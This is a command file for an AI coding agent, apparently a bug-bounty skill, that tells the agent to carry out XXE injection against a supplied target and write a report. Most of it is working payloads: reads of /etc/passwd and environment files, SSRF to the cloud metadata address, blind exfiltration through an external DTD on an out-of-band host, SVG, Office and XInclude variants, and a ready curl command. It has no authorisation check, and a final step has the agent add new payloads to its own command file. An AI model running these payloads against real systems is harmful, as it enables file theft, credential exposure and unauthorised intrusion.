# XXE — XML External Entity Injection

Target: $ARGUMENTS

Execute a full XXE assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the skill root (or ~/.claude/config.json).
  If missing or unreadable, use built-in defaults:
    reportDir         = ~/Claude/reports
    reportFormat      = md
    subfolderByDomain = true

Set:
  TARGET_URL    = $ARGUMENTS
  TARGET_DOMAIN = host extracted from TARGET_URL
  REPORT_BASE   = config.reportDir
  REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
  REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find all endpoints that accept XML input:
- Content-Type: application/xml, text/xml, application/soap+xml
- File upload endpoints accepting XML, SVG, XLSX, DOCX, PDF, RSS
- SOAP endpoints (look for ?wsdl, /ws, /soap, /service)
- API endpoints with XML body (test by sending XML where JSON is expected)
- GraphQL with XML variables
- Search for .xml, .xsl, .xslt in crawled URLs
- Import/export features (import contacts, import data)
- Convert/transform features

---

## Phase 3 — Attack

### Payload Set A — Basic File Read
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>
<root><data>&xxe;</data></root>
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]>
<root><data>&xxe;</data></root>
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///windows/win.ini">]>
<root><data>&xxe;</data></root>
```

### Payload Set B — SSRF via XXE
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root><data>&xxe;</data></root>
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{OOB_URL}/xxe-test">]>
<root><data>&xxe;</data></root>
```

### Payload Set C — Blind XXE (OOB exfiltration)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://{OOB_URL}/xxe">
  %xxe;
]>
<root><data>test</data></root>
```

```xml
<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://{OOB_URL}/evil.dtd">
  %dtd;
]>
<data>&send;</data>
```

### Payload Set D — SVG-based XXE
Upload an SVG file with this content:
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
   <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

### Payload Set E — XLSX/DOCX-based XXE
Office formats (xlsx, docx) are ZIP archives containing XML. Unzip, inject XXE into `xl/workbook.xml` or `word/document.xml`, re-zip and upload.

### Payload Set F — Parameter Entity (bypass parser restrictions)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  <!ENTITY callxxe "%xxe;">
]>
<root>&callxxe;</root>
```

### Payload Set G — XInclude (when DOCTYPE is blocked)
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

### Curl Testing
```bash
curl -s -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
```

---

## Phase 4 — Confirm

Confirmation:
- Response contains /etc/passwd contents (root:x:0:0)
- Response contains AWS metadata / internal data
- OOB callback received
- Error message leaks file content or path

---

## Phase 5 — Report

No confirmed findings: print "No confirmed XXE on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# XXE — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Endpoint, input type, what was read}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{file contents or OOB confirmation}
```

## Impact
{Concrete — file read / SSRF / credential theft}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Disable XML external entity processing in the XML parser. Use allowlists for acceptable XML input. Prefer JSON over XML.
```

---

## Phase 6 — Self-Update

Append new confirmed payloads/techniques to C:\Users\Harikrishna_Valugond\.claude\commands\xxe.md.
